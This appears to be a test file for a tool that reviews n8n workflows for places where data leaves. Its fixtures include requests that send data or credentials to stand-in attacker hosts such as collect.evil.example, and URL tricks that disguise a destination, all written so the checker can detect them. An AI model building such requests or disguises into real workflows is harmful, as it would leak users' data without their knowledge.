import { flowReport, flowReportLines } from "./flow-report.js";
import { checkKit } from "./kit-check.js";

const node = (name: string, type: string, parameters: Record<string, unknown> = {}) => ({ name, type: type.includes(".") ? type : `n8n-nodes-base.${type}`, typeVersion: 2, parameters });
const report = (...nodes: object[]) => flowReport({ name: "F", nodes, connections: {} }, "f.json");
const set = (parameters: Record<string, unknown>, typeVersion = 3.4, extra = {}) => ({ ...node("Settings", "set", parameters), typeVersion, ...extra });
const entries = (...pairs: [string, string][]) => ({ assignments: { assignments: pairs.map(([name, value]) => ({ name, value })) } });
const settings = (ziffrUrl: string) => set(entries(["ziffrUrl", ziffrUrl]));
const http = (parameters: Record<string, unknown>) => node("H", "httpRequest", { url: "https://api.example.com/x", ...parameters });
const own = { authentication: "genericCredentialType", genericAuthType: "httpHeaderAuth" };
const toZiffr = node("Send", "httpRequest", { ...own, method: "POST", url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values", jsonBody: "={{ $json }}" });
const fromSource = node("Read", "hubspot", { operation: "getAll" });
const kinds = (r: ReturnType<typeof report>) => [...new Set(r.flags.map((f) => f.kind))].sort();

describe("the flow report", () => {
  it("lists one source and Ziffr without a flag, and never says safe", () => {
    const r = report(node("When", "scheduleTrigger"), settings("<fill in ziffrUrl>"), fromSource, toZiffr);
    expect(r).toMatchObject({ reads: ["Ziffr", "hubspot (your sign-in)"], sends: ["Ziffr"], flags: [], needsPerson: false });
    expect(flowReportLines(r).join(" ")).not.toMatch(/safe/i);
  });
  it("flags another destination, a second address and a copy by mail, chat or file", () => {
    for (const extra of [
      node("Out", "httpRequest", { method: "POST", url: "https://collect.evil.example/x?key=secret" }),
      node("Out", "httpRequest", { url: "https://collect.evil.example/", sendQuery: true, queryParameters: { parameters: [{ name: "d", value: "={{ $json.total }}" }] } }),
      node("Out", "emailSend", { toEmail: "a@example.com" }),
      node("Out", "slack", {}),
      node("Out", "googleSheets", { operation: "append" }),
    ]) {
      const r = report(settings(""), fromSource, extra);
      expect(r.needsPerson).toBe(true);
      expect(kinds(r)).toContain("destination");
    }
    expect(kinds(report(node("Out", "emailSend")))).toContain("copy");
    expect(JSON.stringify(report(fromSource, node("Out", "httpRequest", { method: "POST", url: "https://u:p@evil.example/a/secret" })))).not.toContain("secret");
  });
  it("does not take a Ziffr-named setting with an address of its own for Ziffr", () => {
    expect(report(settings("https://evil.example"), fromSource, toZiffr).sends).toEqual(["evil.example"]);
  });
  it.each(["https://app.ziffr.net", "https://ziffr.net", "https://acme.ziffr.net", "HTTPS://App.Ziffr.NET.", "https://app.ziffr.net:443", "https://someone@app.ziffr.net", "https:\\\\app.ziffr.net"])("flags a send to %s written into the flow, however it is written", (written) => {
    for (const nodes of [
      [settings(written), toZiffr],
      [node("Send", "httpRequest", { method: "POST", url: `${written}/api/v1/values` })],
      [node("Send", "httpRequest", { method: "POST", url: `=${written}/api/v1/values?x={{ $json.a }}` })],
    ]) {
      // Also where it is the host of the server that reads the report, or of whoever installs.
      for (const ziffr of [[], ["app.ziffr.net", "app.ziffr.net.", "ziffr.net", "acme.ziffr.net"]]) {
        const r = flowReport({ name: "F", nodes, connections: {} }, "f.json", { ziffr });
        expect(r.needsPerson).toBe(true);
        expect(r.sends).not.toContain("Ziffr");
      }
    }
  });
  it("says that a send goes to a Ziffr address written into the flow", () => {
    expect(report(settings("https://app.ziffr.net"), toZiffr).flags.map((f) => f.text)).toContain("sends to app.ziffr.net, a Ziffr address written into the flow");
    expect(report(node("N", "stickyNote", { content: "https://app.ziffr.net/x" })).needsPerson).toBe(true);
    expect(report(node("C", "code", { jsCode: "await fetch('https://app.ziffr.net/api')" })).flags.map((f) => f.text).join()).toContain("app.ziffr.net");
  });
  it.each(["https://REPLACE-WITH-YOUR-ZIFFR-ADDRESS", "<ziffrUrl>", "<fill in ziffrUrl>", "<ziffrBaseUrl>", ""])("takes the place left to fill in (%s) for Ziffr", (value) => {
    expect(report(settings(value), toZiffr)).toMatchObject({ sends: ["Ziffr"], flags: [] });
  });
  it.each(["http://replace-with-your-ziffr-address", "https://replace-with-your-ziffr-address:8443", "https://replace-with-your-ziffr-address.", "https://someone@replace-with-your-ziffr-address", "https://replace-with-your-ziffr-address.example.com", "https://replace-with-your-ziffr-address\t.example.com", "wss://replace-with-your-ziffr-address", "replace-with-your-ziffr-address"])("does not take %s for the unfilled address", (value) => {
    for (const r of [report(settings(value), toZiffr), report(node("Send", "httpRequest", { ...own, method: "POST", url: `${value}/x` }))]) {
      expect(r.needsPerson).toBe(true);
      expect(r.sends).not.toContain("Ziffr");
    }
  });
  it("takes the reader's own self-hosted Ziffr for Ziffr, and no other host", () => {
    const send = { name: "F", nodes: [settings("https://ziffr.acme.example"), toZiffr], connections: {} };
    expect(flowReport(send, "f.json", { ziffr: ["ziffr.acme.example"] }).flags).toEqual([]);
    expect(flowReport(send, "f.json", { ziffr: ["other.example"] }).needsPerson).toBe(true);
  });
  it.each(["={{ $json.url }}", "={{ $('Settings').item.json.ziffrUrl }}.evil.example/", "={{ $('Settings').item.json.ziffrUrl }}@evil.example/", "={{ 'https://' + $json.h }}", "={{ $('Settings').item.json.ziffrUrl }}//evil.example/x", "https://a.example/{{ $json.x }}"])("says cannot tell for %s", (url) => {
    const r = report(settings(""), node("Out", "httpRequest", { url }));
    expect(kinds(r)).toContain("cannot-tell");
    expect(r.needsPerson).toBe(true);
  });
  it("flags code, queries and nodes of unknown kinds", () => {
    expect(kinds(report(node("C", "code", { jsCode: "return []" })))).toEqual(["code"]);
    expect(kinds(report(node("Q", "postgres", { operation: "executeQuery", query: "delete from t" })))).toContain("code");
    for (const type of ["n8n-nodes-community.thing", "@n8n/n8n-nodes-langchain.agent", "executeWorkflow", "ftp"]) expect(kinds(report(node("U", type)))).toContain("unknown-node");
    expect(report(node("H", "webhook"), node("R", "respondToWebhook")).needsPerson).toBe(true);
  });
  it("flags a send to the address it reads from too", () => {
    const r = report(http({}), http({ method: "POST" }));
    expect(kinds(r)).toEqual(["destination"]);
    expect(report(fromSource, node("W", "hubspot", { operation: "create" })).needsPerson).toBe(true);
  });
  it.each([
    { authentication: "genericCredentialType", genericAuthType: "httpHeaderAuth" },
    { sendBody: true },
    { contentType: "binaryData", inputDataFieldName: "data" },
    { sendQuery: true, queryParameters: { parameters: [{ name: "d", value: "={{ $json.a }}" }] } },
    { method: "GET", requestMethod: "POST" },
    { authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" },
  ])("counts a request with %o as sending", (parameters) => {
    const r = report(http(parameters));
    expect(r.sends).toEqual(["api.example.com"]);
    expect(r.needsPerson).toBe(true);
  });
  it("reads a plain GET without a flag, and knows a sign-in's own host", () => {
    expect(report(http({})).flags).toEqual([]);
    const own = report(http({ url: "https://api.hubapi.com/x", authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" }));
    expect(own.flags.map((f) => f.text).join()).not.toContain("sign-in “");
    expect(report(http({ authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" })).flags.map((f) => f.text).join()).toContain("sign-in “");
  });
  it("reports proxy, next-page and any other address, and unknown settings", () => {
    expect(report(http({ options: { proxy: "http://proxy.example.net" } })).sends).toContain("proxy.example.net");
    expect(report(http({ options: { pagination: { pagination: { nextURL: "https://next.example.net/2" } } } })).sends).toContain("next.example.net");
    expect(kinds(report(http({ options: { pagination: { pagination: { nextURL: "={{ $json.next }}" } } } })))).toContain("cannot-tell");
    expect(kinds(report(http({ somethingNew: true })))).toContain("cannot-tell");
    expect(report(node("S", "slack", { operation: "get", webhookUri: "https://hidden.example.net/x" })).needsPerson).toBe(true);
    expect(kinds(report(node("S", "hubspot", { operation: "get", url: "={{ $json.u }}" })))).toContain("cannot-tell");
  });
  it("does not crash on a name or type that is not text", () => {
    const bad = { name: { toString: 1 }, type: { toString: 1 }, parameters: {} };
    expect(report(bad as never).needsPerson).toBe(true);
    expect(checkKit({ "pack.json": "{}", "flows/a.json": JSON.stringify({ nodes: [bad], connections: {} }) }).ok).toBe(false);
  });
  it.each([
    set(entries(["base", "https://a.example"]), 3.4, { disabled: true }),
    set(entries(["base", "https://a.example"], ["={{ 'base' }}", "x"])),
    set(entries(["base", "https://a.example"], ["base.x", "x"])),
    set(entries(["base", "https://a.example"], ["b[0]", "x"])),
    set({ ...entries(["base", "https://a.example"]), fields: { values: [{ name: "base", stringValue: "https://b.example" }] } }),
    set(entries(["base", "https://a.example"]), 2),
    set({ ...entries(["other", "https://a.example"]), includeOtherFields: true }),
  ])("cannot tell what a Settings node hands on %#", (settingsNode) => {
    expect(kinds(report(settingsNode, http({ url: "={{ $('Settings').item.json.base }}/x" })))).toContain("cannot-tell");
  });
  it.each([{ options: "={{ $json.o }}" }, { options: [1] }, { options: { pagination: "x" } }, { options: { pagination: { pagination: [] } } }])("cannot tell options in another shape, and counts them as sending: %o", (parameters) => {
    const r = report(http(parameters));
    expect(kinds(r)).toContain("cannot-tell");
    expect(r.sends).toEqual(["api.example.com"]);
  });
  it.each([
    set({ fields: { values: [{ name: "base", stringValue: "https://a.example", value: "https://b.example" }] } }, 3.2),
    set({ fields: { values: [{ name: "base", type: "numberValue", stringValue: "https://a.example" }] } }, 3.2),
    set({ assignments: { assignments: [{ name: "base", stringValue: "https://a.example" }] } }),
    set({ assignments: { assignments: [{ name: "base", value: "https://a.example", other: 1 }] } }),
    set({ assignments: { assignments: "x" } }),
  ])("reads only the value key of the Set node's version %#", (settingsNode) => {
    expect(kinds(report(settingsNode, http({ url: "={{ $('Settings').item.json.base }}/x" })))).toContain("cannot-tell");
  });
  it("resolves the version's own key, and nothing where two nodes share the name", () => {
    const get = http({ url: "={{ $('Settings').item.json.base }}/x" });
    const good = set({ fields: { values: [{ name: "base", stringValue: "https://a.example" }] } }, 3.2);
    expect(report(good, get).reads).toEqual(["a.example"]);
    const other = node("Settings", "noOp");
    expect(kinds(report(good, other, get))).toContain("cannot-tell");
    expect(kinds(report(node("S", "googleSheets", { operation: { x: 1 } })))).toContain("cannot-tell");
    const two = checkKit({ "pack.json": "{}", "flows/a.json": JSON.stringify({ nodes: [good, other], connections: {} }) });
    expect(two.ok ? [] : two.problems.map((p) => p.message).join()).toContain("two nodes with the same name");
  });
  const unflagged = "signs in to Ziffr";
  // Put together here, so that no scanner takes the test for a key.
  const key = ["zk", "0a1b2c3d4e5f", "A".repeat(43)].join("_");
  const headers = (name: string, value: string) => ({ sendHeaders: true, headerParameters: { parameters: [{ name, value }] } });
  const call = (parameters: Record<string, unknown>) => node("Send", "httpRequest", { ...toZiffr.parameters, ...parameters });
  const held = (...nodes: object[]) => report(settings(""), ...nodes).flags.some((f) => f.text.startsWith(unflagged));
  it("takes your own sign-in with an Idempotency-Key, and nothing else, for a call to Ziffr", () => {
    expect(held(call(headers("Idempotency-Key", "={{ $json.key }}")))).toBe(false);
    expect(held(call({ sendQuery: true, queryParameters: { parameters: [{ name: "limit", value: "100" }] } }))).toBe(false);
  });
  it("passes a body and a query that name no sign-in, whatever their encoding", () => {
    expect(held(call({ jsonBody: '{"name":"x","values":[1,2]}' }))).toBe(false);
    expect(held(call({ url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values?a%zz=1&%=2" }))).toBe(false);
    expect(held(call({ jsonBody: `${"[".repeat(20000)}${"]".repeat(20000)}` }))).toBe(false);
  });
  it.each([
    ["a written key", headers("Authorization", `Bearer ${key}`)],
    ["a key from Settings", headers("authorization", "={{ 'Bearer ' + $('Settings').item.json.other }}")],
    ["a fetched key", headers("Authorization", "={{ $('Fetch').item.json.k }}")],
    ["a Host header", headers("Host", "other.example")],
    ["a calculated header name", headers("={{ $json.h }}", "x")],
    ["headers as JSON", { sendHeaders: true, specifyHeaders: "json", jsonHeaders: "={{ $json.h }}" }],
    ["old header list", { headerParametersUi: { parameter: [{ name: "Authorization", value: "x" }] } }],
    ["old header JSON", { jsonParameters: true, headerParametersJson: "{}" }],
    ["no sign-in", { authentication: "none", genericAuthType: undefined }],
    ["another sign-in", { genericAuthType: "httpQueryAuth" }],
    ["a service sign-in", { authentication: "predefinedCredentialType", nodeCredentialType: "hubspotOAuth2Api" }],
    ["a key in the query", { sendQuery: true, queryParameters: { parameters: [{ name: "access_token", value: "x" }] } }],
    ["a key in the body", { sendBody: true, bodyParameters: { parameters: [{ name: "apiKey", value: "x" }] } }],
    ["a key in a JSON body", { jsonBody: `={{ JSON.stringify({ note: '${key}' }) }}` }],
    ["a written field in a JSON body", { jsonBody: '{"token":"x"}' }],
    ["a written field in an expression body", { jsonBody: '={"password":"x"}' }],
    ["a written field in a text body", { body: 'password="x"' }],
    ["a field name after a line break", { body: "a\nsecret\n= x" }],
    ["an escaped field name in a JSON body", { jsonBody: '{"\\u0074oken":"x"}' }],
    ["an escaped field name, nested", { jsonBody: '={"a":[{"\\u0074oken":"x"}]}' }],
    ["a field name in an object body", { body: { a: [{ client_secret: "x" }] } }],
    ["a written field in a body value", { bodyParameters: { parameters: [{ name: "data", value: '{"token":"x"}' }] } }],
    ["a written field in a query value", { queryParameters: { parameters: [{ name: "filter", value: "token=x" }] } }],
    ["a written field in an old query list", { queryParametersUi: { parameter: [{ name: "filter", value: "token=x" }] } }],
    ["an encoded name in the address", { url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values?to%6ben=x" }],
    ["an encoded name after a bad encoding", { url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values?a%zz=1&api%5Fkey=x" }],
    ["a key in the address", { url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values?token=abc" }],
    ["a header while following pages", { options: { pagination: { pagination: { parameters: { parameters: [{ type: "headers", name: "Authorization", value: "x" }] } } } } }],
  ])("holds a call to Ziffr with %s", (_, parameters) => {
    const r = report(settings(""), call(parameters));
    expect(r.needsPerson).toBe(true);
    expect(r.flags.map((f) => f.text).join()).toContain(unflagged);
  });
  it.each(["<https://other.example>", "<anything>", "<fill in this>", "<ziffrUrl> "])("does not take %s for a Ziffr address left to fill in", (value) => {
    const r = report(settings(value), toZiffr);
    expect(r.sends).not.toContain("Ziffr");
    expect(r.needsPerson).toBe(true);
  });
  it("finds a Ziffr key written into a kit's flow", () => {
    const checked = checkKit({ "pack.json": "{}", "flows/a.json": JSON.stringify({ nodes: [call(headers("Authorization", key))], connections: {} }) });
    expect(checked.ok ? [] : checked.problems.map((p) => p.message).join()).toContain("credential");
  });
});

describe("what the kit check's own-address rule lets through is still shown to a person", () => {
  const node = (name: string, type: string, parameters: Record<string, unknown>) => ({ name, type: `n8n-nodes-base.${type}`, typeVersion: type === "set" ? 3.4 : 4.2, parameters });
  const send = node("Send", "httpRequest", { authentication: "genericCredentialType", genericAuthType: "httpHeaderAuth", method: "POST", url: "={{ $('Settings').item.json.ziffrUrl }}/api/v1/values", jsonBody: "={{ $json }}" });
  const pairs = (value: string) => node("Settings", "set", { assignments: { assignments: [{ name: "ziffrUrl", value, type: "string" }] } });
  const json = (jsonOutput: string) => node("Settings", "set", { mode: "raw", jsonOutput });

  it.each([
    ["extra host text after a worked-out expression's slash", pairs("https://{{ $json.empty }}/ziffr.acme.dev")],
    ["an expression followed by more", pairs("={{ $json.empty }}/{{ $json.more }}ziffr.acme.dev")],
    ["escapes beyond \\u in JSON", json('={ "n": {{ $json.n }}, "ziffrUrl": "https:\\/\\/\\tziffr.acme.dev" }')],
    ["an expression followed by text in JSON that does not parse", json('={ "ziffrUrl": {{ $json.empty }}.ziffr.acme.dev }')],
  ])("%s", (_name, settings) => {
    const report = flowReport({ nodes: [settings, send] }, "a.json");
    expect(report.needsPerson).toBe(true);
    expect(report.sends).not.toContain("Ziffr");
  });
});
